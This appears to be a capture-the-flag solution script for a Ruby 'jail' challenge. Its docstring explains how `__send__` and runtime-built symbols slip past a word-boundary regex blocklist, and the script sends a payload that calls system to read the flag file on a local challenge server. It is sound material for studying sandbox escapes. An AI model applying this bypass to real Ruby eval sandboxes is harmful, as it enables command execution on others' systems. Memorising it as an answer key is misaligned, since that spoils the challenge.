#!/usr/bin/env python3
"""Solution for misc-rubyjail-wordbound ("paperdesk console").

The blocklist is a word-anchored regex:

    /\\b(system|exec|eval|send|public_send|method|call|File|IO|flag|cat|...)\\b/

Two facts undo it:

  * `__send__` is Ruby's own alias for `send`, and `\\bsend\\b` does not match
    inside it: the characters either side of "send" are underscores, which are
    word characters, so there is no word boundary there. `__send__` therefore
    survives a list that was clearly written to stop `send`.
  * a method name is a symbol, and a symbol can be built at runtime from
    strings, so the banned words never appear in the source text:
    ("sys"+"tem").to_sym.

With those two, __send__ takes an argument list exactly like a normal call.

Usage:  python3 solution/solve.py [--host 127.0.0.1] [--port 8094]
"""
import argparse
import re
import socket
import sys

FLAG_RE = re.compile(r"rectf26\{[^}]+\}")


def payload() -> str:
    return '__send__(("sys"+"tem").to_sym, "c"+"at /fl"+"ag")'


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=8094)
    args = ap.parse_args()

    src = payload()
    print(f"[*] payload: {src}")
    with socket.create_connection((args.host, args.port), timeout=10) as s:
        s.sendall(src.encode() + b"\n")
        s.settimeout(8)
        out = b""
        while True:
            try:
                chunk = s.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            out += chunk

    text = out.decode("utf-8", "replace")
    print(text.strip())
    m = FLAG_RE.search(text)
    if not m:
        print("[-] no flag in the response")
        return 1
    print(m.group(0))
    print(m.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
